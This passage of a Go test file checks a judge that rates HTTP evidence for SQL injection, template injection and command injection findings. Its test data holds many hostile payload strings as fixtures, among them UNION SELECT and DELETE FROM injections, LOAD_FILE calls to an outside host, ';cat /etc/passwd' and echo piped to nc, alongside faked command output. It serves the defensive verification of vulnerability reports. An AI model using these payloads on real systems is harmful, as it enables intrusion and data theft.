		{"a login that was refused for another quote", "SQL injection", impactDoubt, []citedExchange{cite("proof", at+"admin%27", 401, "Wrong password"), cite("proof", at+"admin%27--+-", 302, "", "Location", "/home")}},
		{"refusals that differ", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"admin%27", 401, "Wrong password"), cite("proof", at+"admin%22", 401, "Unknown user")}},
		{"one quote, the normal page twice", "SQL injection", impactDoubt, []citedExchange{base, base, cite("proof", at+"1%27", 500, "oops")}},
		{"a page that is never the same", "SQL injection", impactDoubt, []citedExchange{cite("proof", at+"1%27", 200, "red"), cite("proof", at+"1%27", 200, "blue"), cite("proof", at+"1%27%27", 200, "green")}},
		{"a normal page that names the login", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 200, "chair", "Location", "/login"), cite("proof", at+"admin%27--+-", 302, "", "Location", "/home")}},
		{"a UNION without its result", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"-1+UNION+SELECT+1234*4321", 200, none)}},
		{"a literal without a UNION", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27,%27kq7wz3m%27", 200, "<li>kq7wz3m</li>")}},
		{"one quote and two, the page names the value", "SQL injection", impactOK, []citedExchange{cite("baseline", at+"red+chair", 200, "red chair found"), cite("proof", at+"red+chair%27", 200, "oops"), cite("proof", at+"red+chair%27%27", 200, "red chair'' found")}},

		// The statement can work without a trace in the answer.
		{"refused with a second statement", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"admin", 401, "Wrong password"), cite("proof", at+"a%27%3BINSERT+INTO+users+VALUES(1)--", 401, "Wrong password")}},
		{"refused with a call to another host", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27+UNION+SELECT+LOAD_FILE(%27//x.test/a%27)", 403, "Forbidden")}},
		{"refused with a quote and an address", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27//x.test/a", 403, "Forbidden")}},
		{"the baseline reads like a block page", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"7", 200, "<td>7</td><td>Request rejected</td>"), cite("proof", at+"7%27", 200, "<td>7</td><td>Request rejected</td><td>8</td>")}},
		{"refused with a statement without a quote", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%3BDELETE+FROM+carts", 403, "Forbidden")}},
		{"refused with a quote and a semicolon", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27%3Bx", 403, "Forbidden")}},
		{"refused with a semicolon", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%3Bx", 403, "Forbidden")}},
		{"refused with a value of the database", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1-convert(int,db_name())", 401, "Unauthorized: cannot read 'shopdb'")}},
		{"refused with a delay in words", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1+waitfor+delay+%270:0:5%27", 401, "Unauthorized")}},
		{"refused with an address", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%3B//x.test/a", 403, "Forbidden")}},
		{"a filter in front of both", "SQL injection", impactRefuse, []citedExchange{cite("baseline", at+"1", 400, "Your request was blocked"), cite("proof", at+"1%27+AND+1=1", 400, "Your request was blocked")}},
		{"refused on two routes", "SQL injection", impactRefuse, []citedExchange{cite("proof", at+"1%27", 401, "Unauthorized"), cite("proof", "https://app.test/users?name=1%27", 401, "Access denied")}},
		{"refused without a text", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%27", 403, "")}},
		{"a wrong password", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1%27", 401, "Wrong password for root@localhost")}},
		{"refused in the words of the database", "SQL injection", impactDoubt, []citedExchange{base, cite("proof", at+"1+UNION+SELECT+user()", 403, "Access denied for root@localhost")}},
		{"an error that reads like a filter, as a normal page does", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"7", 200, "<td>Request rejected</td>"), cite("proof", at+"7%27+OR+1=1", 500, "<td>Request rejected</td><td>8</td>")}},
		{"refused with a long header", "SQL injection", impactRefuse, []citedExchange{base, cite("proof", at+"1%27", 403, "Forbidden", "req:X-Trace", strings.Repeat("a b ", maxImpactPayload))}},
		{"the same payload many times", "SQL injection", impactRefuse, slices.Repeat([]citedExchange{cite("proof", at+"abcdef%27", 403, "Forbidden")}, maxImpactPayloads+1)},
	})
}

// heavyJSON is a page with too much to compare: the path of every field counts, and
// here each has a long one.
func heavyJSON() string {
	heavy := `{"` + strings.Repeat("k", 4096) + `":[0`
	for i := range 2048 {
		heavy += "," + strconv.Itoa(i+1)
	}
	return heavy + "]}"
}

// The comparison of the pages has its own bounds.
func TestImpactPageComparisonIsBounded(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/items?id="
	page, other := strings.Repeat("chair ", 100), "nothing"
	pair := []citedExchange{cite("proof", at+"1%27+AND+1=1", 200, page), cite("proof", at+"1%27+AND+1=2", 200, other)}
	extra := func(n int, body string) (out []citedExchange) {
		for i := range n {
			out = append(out, cite("supporting", fmt.Sprintf("https://app.test/x%d?a=1&b=2", i), 200, body))
		}
		return append(append(out, cite("baseline", at+"1", 200, page)), pair...)
	}
	runImpactTests(t, []impactTest{
		{"the most exchanges", "SQL injection", impactOK, extra(maxImpactSplit-3, "x")},
		{"one more", "SQL injection", impactDoubt, extra(maxImpactSplit-2, "x")},
		{"large pages", "SQL injection", impactDoubt, extra(1, strings.Repeat("a b ", maxImpactPages/4))},
		{"the largest pages", "SQL injection", impactOK, extra(1, strings.Repeat("a", maxImpactPages-2*len(page)-len(other)))},
		{"a page with too much to compare", "SQL injection", impactDoubt, []citedExchange{cite("baseline", at+"1", 200, page), pair[0], cite("proof", at+"1%27+AND+1=2", 200, heavyJSON())}},
	})

	// Answers that take seconds to compare are not compared, and speak for the claim.
	const me = "https://app.test/api/me"
	two := func(size int) []citedExchange {
		return []citedExchange{cite("proof", me, 200, ""), cite("proof", me, 200, strings.Repeat("x", size))}
	}
	if costly(two(maxImpactCompared/2)) || !costly(two(maxImpactCompared/2+1)) {
		t.Error("the size of the compared answers is not bounded")
	}
	token := testJWT("none", `{"sub":"bob"}`, "")
	for size, want := range map[int][3]string{1000: {impactRefuse, impactDoubt, impactDoubt}, maxImpactCompared / 8: {impactOK, impactOK, impactOK}} {
		text := func(word string) string {
			var b strings.Builder
			for i := 0; b.Len() < size; i++ {
				fmt.Fprintf(&b, "%s%d ", word, i)
			}
			return b.String()
		}
		anon := cite("baseline", me, 401, text("login"))
		runImpactTests(t, []impactTest{
			{fmt.Sprintf("a refused token, %d bytes", size), "CWE-347", want[0], []citedExchange{anon, anon, cite("proof", me, 401, text("login"), "req:Authorization", "Bearer "+token)}},
			{fmt.Sprintf("two pages without anything in common, %d bytes", size), "IDOR", want[1], []citedExchange{cite("supporting", me+"/x", 200, text("other")),
				cite("baseline", me, 200, text("alice"), "req:Cookie", "sid=1"), cite("proof", me, 200, text("bobby"), "req:Cookie", "sid=2")}},
			{fmt.Sprintf("the page of a missing file, %d bytes", size), "Path traversal", want[2], []citedExchange{cite("supporting", me+"/x", 200, text("other")),
				cite("baseline", at+"nope", 200, "not found "+text("alice")), cite("proof", at+"../notes", 200, text("alice"))}},
		})
	}
	rendered := func(size int) string {
		base, fill := cite("baseline", at+"bob", 200, ""), strings.Repeat("a b ", size/4)
		base.Answer.Body = []byte("Hello bob" + fill)
		return impactOutcome(t, "rendered", judgeSSTI([]citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114"+fill)}, false))
	}
	if small, large := rendered(maxImpactPages/2-100), rendered(maxImpactPages/2); small != impactShown || large != impactOK {
		t.Errorf("the pages of a template: %s, larger ones %s", small, large)
	}
	most := strings.Repeat("a", (maxImpactPages-len("Hello bob Hello 5332114 "))/2)
	runImpactTests(t, []impactTest{{"the largest pages of a template", "SSTI", impactShown, []citedExchange{cite("baseline", at+"bob", 200, "Hello bob "+most), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114 "+most)}}})
}

func TestImpactSSTI(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/hello?name="
	base := cite("baseline", at+"bob", 200, "Hello bob")
	runImpactTests(t, []impactTest{
		{"computed", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114")}},
		{"computed, same identity with browser differences", "SSTI", impactShown, []citedExchange{
			cite("baseline", at+"bob", 200, "Welcome to your personal profile, bob", "req:Cookie", "sid=A", "req:User-Agent", "browser"),
			cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Welcome to your personal profile, 5332114", "req:Cookie", "sid=A", "req:User-Agent", "tool")}},
		{"computed, different cookie identity", "SSTI", impactOK, []citedExchange{
			cite("baseline", at+"bob", 200, "Welcome to your personal profile, bob", "req:Cookie", "sid=A"),
			cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Welcome to your personal profile, 5332114", "req:Cookie", "sid=B")}},
		{"computed, different jwt in custom header", "SSTI", impactOK, []citedExchange{
			cite("baseline", at+"bob", 200, "Hello bob", "req:X-Custom", testJWT("HS256", `{"sub":"alice"}`, "sig1")),
			cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114", "req:X-Custom", testJWT("HS256", `{"sub":"bob"}`, "sig2"))}},
		{"computed, added empty flag parameter", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D&preview=", 200, "Hello 5332114")}},
		{"grouped", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"$%7B1234*4321%7D", 200, "Hello 5,332,114")}},
		{"repeated string", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"%7B%7B7*%277%27%7D%7D", 200, "Hello 7777777")}},
		{"on the page that shows it later", "SSTI", impactOK, []citedExchange{post(cite("supporting", "https://app.test/profile", 302, ""), `{"name":"{{1234*4321}}"}`, "Content-Type", "application/json"), cite("proof", "https://app.test/me", 200, "Hello 5332114")}},
		{"output of a command", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7Bcycler%7D%7D", 200, "Hello uid=33(www-data) gid=33(www-data)")}},
		{"the baseline has the number", "SSTI", impactDoubt, []citedExchange{cite("baseline", at+"bob", 200, "Hello bob, visitor 5332114"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello you, visitor 5332114")}},
		{"the number is part of another", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 953321140")}},
		{"the number ends another", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 95332114")}},
		{"the request holds the result as a name", "SSTI", impactDoubt, []citedExchange{post(cite("proof", at+"x", 200, "Hello, field 5332114"), `{"a":"{{1234*4321}}","5332114":"b"}`)}},
		{"the number begins another", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 53321149")}},
		{"a header holds the result", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello, trace 5332114", "req:X-Trace", "5332114")}},
		{"the request holds the result", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D&ref=5332114", 200, "Hello, ref 5332114")}},
		{"a short number", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Hello 49")}},
		{"no expression", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7Bconfig%7D%7D", 200, "Hello Config")}},
		{"a calculation outside of a template", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"1234*4321", 200, "Hello 5332114")}},
		{"a difference in a template", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"%7B%7B99999-1234%7D%7D", 200, "Hello 98765")}},
		{"error of the engine in the baseline too", "SSTI", impactDoubt, []citedExchange{cite("baseline", at+"bob", 500, "jinja2.exceptions.UndefinedError: a"), cite("proof", at+"%7B%7B", 500, "jinja2.exceptions.UndefinedError: b")}},
		{"error of the engine", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B", 500, "jinja2.exceptions.TemplateSyntaxError: unexpected end")}},
		{"callback", "SSTI", impactOK, []citedExchange{base, called(cite("proof", at+"%7B%7Bconfig%7D%7D", 200, "Hello"), 1)}},

		{"literal", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}")}},
		{"literal of a request that stores", "SSTI", impactDoubt, []citedExchange{base, post(cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}"), "")}},
		{"literal in an error", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 500, "Unexpected sign: Hello {{1234*4321}}")}},
		{"literal and a number in other digits", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Name {{7*7}}, hello \u0664\u0669")}},
		{"small literal", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Hello {{7*7}}")}},
		{"literal on a page with a number", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Hello {{7*7}}, 3 messages")}},
		{"literal with a result of nine digits", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B99999*9999%7D%7D", 200, "Hello {{99999*9999}}")}},
		{"literal with a result of ten digits", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B99999*99999%7D%7D", 200, "Hello {{99999*99999}}")}},
		{"literal with a long text as its result", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B%27abcdef%27%2B%27ghijkl%27%7D%7D", 200, "Hello {{'abcdef'+'ghijkl'}}")}},
		{"literal, next to a range and a price", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D&size=15000-2000", 200, "Hello {{7*7}}, 13,000")}},
		{"literal, the baseline has the small number", "SSTI", impactRefuse, []citedExchange{cite("baseline", at+"bob", 200, "Hello bob 49"), cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Hello {{7*7}}")}},
		{"one expression of two is literal", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D$((8*8))", 200, "Hello {{7*7}}")}},
		{"literal, blind", "Blind SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}")}},
		{"literal and the result", "SSTI", impactShown, []citedExchange{cite("baseline", at+"bob", 200, "Name bob, hello bob"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Name {{1234*4321}}, hello 5332114")}},
		{"the result on another page than the baseline", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Name {{1234*4321}}, hello 5332114")}},
		{"the result with another status", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 500, "Hello 5332114")}},
		{"a page with a new token each time", "SSTI", impactShown, []citedExchange{cite("baseline", at+"bob", 200, "Hello bob <i>9f86d081884c7d65</i>"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114 <i>af86d081884c7d66</i>")}},
		{"a page that calculates", "SSTI", impactOK, []citedExchange{cite("baseline", at+"2", 200, "Result: 2"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Result: 5332114")}},
		{"a name with a digit", "SSTI", impactShown, []citedExchange{cite("baseline", at+"bob7", 200, "Hello bob7"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114")}},
		{"a calculation outside of a template beside its result", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"a1234*4321", 200, "Hello 5332114a1234*4321")}},
		{"a result right behind a short expression", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"10*100", 200, "Hello 10*1001000")}},
		{"the same expression twice", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D+%7B%7B1234*4321%7D%7D", 200, "Hello 5332114 5332114")}},
		{"an expression without a sign of a template", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%27foobar%27%7C%7C%27xyz%27", 200, "Hello foobarxyz")}},
		{"one brace", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B1234*4321%7D", 200, "Hello 5332114")}},
		{"an interface that answers with data", "SSTI", impactOK, []citedExchange{cite("baseline", at+"bob", 200, `{"preview":"bob"}`, "Content-Type", "application/json"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, `{"preview":"5332114"}`, "Content-Type", "application/json")}},
		{"a script that answers with data", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114", "Content-Type", "application/javascript")}},
		{"one brace, next to a template that stays", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B1234*4321%7D%7B%7Bx%7D%7D", 200, "Hello 5332114{{x}}")}},
		{"computed, the normal request is no baseline", "SSTI", impactOK, []citedExchange{cite("supporting", at+"bob", 200, "Hello bob"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114")}},
		{"computed in a request that is too long to compare", "SSTI", impactOK, []citedExchange{cite("baseline", at+"bob"+strings.Repeat("&a=1", 300), 200, "Hello bob"), cite("proof", at+"%7B%7B1234*4321%7D%7D"+strings.Repeat("&a=1", 300), 200, "Hello 5332114")}},
		{"a page that keeps the letters only", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1*%27kqwzmxv%27%7D%7D", 200, "Hello kqwzmxv")}},
		{"literal, the result is in a mailing", "SSTI in the mailing template", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}")}},
		{"literal, the result is in a mail", "SSTI in the confirmation mail", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}")}},
		{"trimmed", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"%7B%7B-+1234*4321+-%7D%7D", 200, "Hello 5332114")}},
		{"literal and a weak result", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Name {{7*7}}, hello 49")}},
		{"literal here, the result in another page", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D", 200, "Name {{7*7}}"), cite("supporting", "https://app.test/mail", 200, "Dear 49")}},
		{"one of two is literal", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}"), cite("proof", at+"%7B%7Bconfig%7D%7D", 200, "Hello Config")}},
		{"another block next to the literal", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D%7B%25+if+x+%25%7D", 200, "Hello {{1234*4321}}")}},
		{"only a baseline", "SSTI", impactDoubt, []citedExchange{base}},

		{"computed without a baseline", "SSTI", impactOK, []citedExchange{cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114")}},
		{"computed, another value differs too", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D&a=b", 200, "Hello 5332114")}},
		{"computed between letters", "SSTI", impactShown, []citedExchange{base, cite("proof", at+"abc%7B%7B1234*4321%7D%7Dxyz", 200, "Hello abc5332114xyz")}},
		{"joined text", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7B%27foo%27%2B%27bar%27%7D%7D", 200, "Hello foobar")}},
		{"an object of the engine", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7Bconfig%7D%7D", 200, "Hello &lt;Config {&#39;DEBUG&#39;: False}&gt;")}},
		{"a class of the language", "SSTI", impactOK, []citedExchange{base, cite("proof", at+"%7B%7Bx.class%7D%7D", 200, "Hello class java.lang.String")}},
		{"a long result can be printed in another form", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"$%7B9999999*9999999%7D", 200, `<input value="${9999999*9999999}">Hello 9.999998E13`)}},
		{"literal, the baseline has the result", "SSTI", impactDoubt, []citedExchange{cite("baseline", at+"bob", 200, "Hello bob, visitor 5332114"), cite("proof", at+"%7B%7B1234*4321%7D%7D", 200, "Hello {{1234*4321}}, visitor 5332114")}},
		{"literal, next to a calculation without a template", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B7*7%7D%7D&size=10*20", 200, "Hello {{7*7}}")}},
		{"encoded literal", "SSTI", impactRefuse, []citedExchange{base, cite("proof", at+"%7B%7B7*%227%22%7D%7D", 200, "Hello {{7*&quot;7&quot;}}")}},
		{"the result of a supporting exchange", "SSTI", impactDoubt, []citedExchange{base, cite("supporting", at+"%7B%7B1234*4321%7D%7D", 200, "Hello 5332114"), cite("proof", at+"ann", 200, "Hello ann")}},
		{"no template at all", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"ann", 200, "Hello ann")}},
		{"literal, and the product of a text that is a number", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B7*%277%27%7D%7D", 200, "Name {{7*'7'}}, hello 49")}},
		{"the address has the result as a name", "SSTI", impactDoubt, []citedExchange{base, cite("proof", at+"%7B%7B1234*4321%7D%7D&5332114=b", 200, "Hello, field 5332114")}},
		{"the result next to a separator that a value holds", "SSTI", impactOK, []citedExchange{cite("baseline", at+"bob&sep=:", 200, "Hello bob"), cite("proof", at+"%7B%7B1234*4321%7D%7D&sep=:", 200, "Hello:5332114")}},
	})
}

func TestImpactRCE(t *testing.T) {
	t.Parallel()
	const at = "https://app.test/ping?host="
	base := timed(cite("baseline", at+"a", 200, "pong"), 70)
	slow := func(ms int64) citedExchange { return timed(cite("proof", at+"a%3Bsleep+5", 200, "pong"), ms) }
	supporting := func(x citedExchange) citedExchange { x.role = "supporting"; return x }
	cookies := ""
	for i := range maxImpactPayloads + 1 {
		cookies += fmt.Sprintf("c%d=abcdef|%d; ", i, i)
	}
	runImpactTests(t, []impactTest{
		{"id", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Bid", 200, "pong uid=33(www-data) gid=33(www-data) groups=33(www-data)")}},
		{"id in the request", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"uid%3D0(root)+gid%3D0", 200, "bad host uid=0(root) gid=0")}},
		{"id in the request, repeated in part", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"a+uid%3D0(root)+gid%3D0+b", 200, "bad host uid=0(root) gid=0")}},
		{"id in the baseline", "RCE", impactDoubt, []citedExchange{cite("baseline", at+"a", 200, "docs: uid=0(root) gid=0(root)"), cite("proof", at+"a%3Bid", 200, "docs: uid=0(root) gid=0(root)!")}},
		{"windows", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%26ver", 200, "Microsoft Windows [Version 10.0.17763.1]")}},
		{"passwd", "Command injection", impactOK, []citedExchange{base, cite("proof", at+"a%3Bcat+/etc/passwd", 200, "root:x:0:0:root:/root:/bin/bash")}},
		{"passwd nobody asked for", "Command injection", impactOK, []citedExchange{base, cite("proof", at+"b", 200, "root:x:0:0:root:/root:/bin/bash")}},
		{"whoami", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Bwhoami", 200, "pong\nwww-data\n")}},
		{"whoami in a container", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Bwhoami", 200, "pong\nnode\n")}},
		{"an account name nobody asked for", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"b", 200, "pong\nroot\n")}},
		{"phpinfo", "RCE", impactOK, []citedExchange{base, cite("proof", at+"a%3Bphpinfo()", 200, "<h1>PHP Version 8.2.1</h1>")}},
		{"a PHP version nobody asked for", "RCE", impactOK, []citedExchange{base, cite("proof", at+"b", 200, "<h1>PHP Version 8.2.1</h1>")}},
		{"whoami without a baseline", "RCE", impactOK, []citedExchange{cite("proof", at+"a%3Bwhoami", 200, "pong\nwww-data\n")}},
		{"marker", "RCE", impactOK, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "pong\nkq7wz3m\n")}},
		{"marker in the echo and in the output", "RCE", impactOK, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "Pinging 10.0.0.1;echo kq7wz3m\n"+strings.Repeat("-", 80)+"\nkq7wz3m\n")}},
		{"marker on a page about echoes", "RCE", impactOK, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "Echo service "+strings.Repeat("-", 80)+" kq7wz3m")}},
		{"marker of the baseline", "RCE", impactDoubt, []citedExchange{cite("baseline", at+"a", 200, "build kq7wz3m"), cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "build kq7wz3m now")}},
		{"computed", "Code injection", impactOK, []citedExchange{base, cite("proof", at+"a%3Bexpr+1234+\\*+4321", 200, "5332114")}},
		{"callback", "RCE", impactOK, []citedExchange{base, called(cite("proof", at+"a%3Bx", 200, "pong"), 2)}},
		{"delay", "Command injection", impactOK, []citedExchange{base, base, slow(5080), slow(5110)}},
		{"no callback is not a refusal", "RCE", impactDoubt, []citedExchange{base, called(cite("proof", at+"a%3Bx", 200, "pong"), 0)}},

		{"only the echo", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")}},
		{"only the echo, in capitals", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"1%3BECHO+kq7wz3m", 200, "bad host 1;ECHO kq7wz3m")}},
		{"a part of the command, in capitals", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"1%3BECHO+kq7wz3m", 200, "running ECHO kq7wz3m")}},
		{"the marker again in another case", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"1%3Becho+KQ7WZ3M", 200, "bad host 1;echo KQ7WZ3M, sent as kq7wz3m")}},
		{"the echo of one of two commands", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"1%3Becho+kq7wz3m&b=1%3Becho+ab9cd8e", 200, "bad host 1;echo kq7wz3m")}},
		{"the echo, another value waits", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"1%3Becho+kq7wz3m&b=1%3Bsleep+5", 200, "bad host 1;echo kq7wz3m")}},
		{"only the encoded echo", "RCE", impactRefuse, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+%22kq7wz3m%22", 200, "bad host 10.0.0.1;echo &quot;kq7wz3m&quot;")}},
		{"the echo, blind", "Blind RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")}},
		{"the echo, a web shell", "RCE via web shell upload", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")}},
		{"the echo, deserialization", "RCE through insecure deserialization", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m")}},
		{"the echo of a call", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+md5_file(1)", 200, "bad host 10.0.0.1;echo md5_file(1)")}},
		{"the echo of a property", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"console.log(oauth2client.id)", 200, "console.log(oauth2client.id) is no host")}},
		{"the echo of an index", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"print(table1%5B0%5D)", 200, "bad host print(table1[0])")}},
		{"the echo of a constant", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"puts+RUBY_VERSION", 200, "bad host puts RUBY_VERSION")}},
		{"the echo of two words", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m+and+more", 200, "bad host 10.0.0.1;echo kq7wz3m and more")}},
		{"the echo of a request that stores", "RCE", impactDoubt, []citedExchange{base, post(cite("proof", at+"10.0.0.1%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;echo kq7wz3m"), "")}},
		{"output into a file", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m+%3E/tmp/x", 200, "bad host 10.0.0.1;echo kq7wz3m >/tmp/x")}},
		{"output and errors into a file", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"a%3Becho+kq7wz3m+%26%3E/tmp/x", 200, "bad host a;echo kq7wz3m &>/tmp/x")}},
		{"output into a pipe", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m%7Cnc+x+1", 200, "bad host 10.0.0.1;echo kq7wz3m|nc x 1")}},
		{"the echo of a nested command", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m+$(x)", 200, "bad host 10.0.0.1;echo kq7wz3m $(x)")}},
		{"the echo after a nested command", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"$(x)%3Becho+kq7wz3m", 200, "bad host $(x);echo kq7wz3m")}},
		{"the echo of a command that also waits", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Bsleep+5%3Becho+kq7wz3m", 200, "bad host 10.0.0.1;sleep 5;echo kq7wz3m")}},
		{"the last line of the output", "RCE", impactDoubt, []citedExchange{base, cite("proof", at+"10.0.0.1%3Becho+kq7wz3m%3Bhostname", 200, "bad host 10.0.0.1;echo kq7wz3m;hostname\nweb01.corp.test")}},
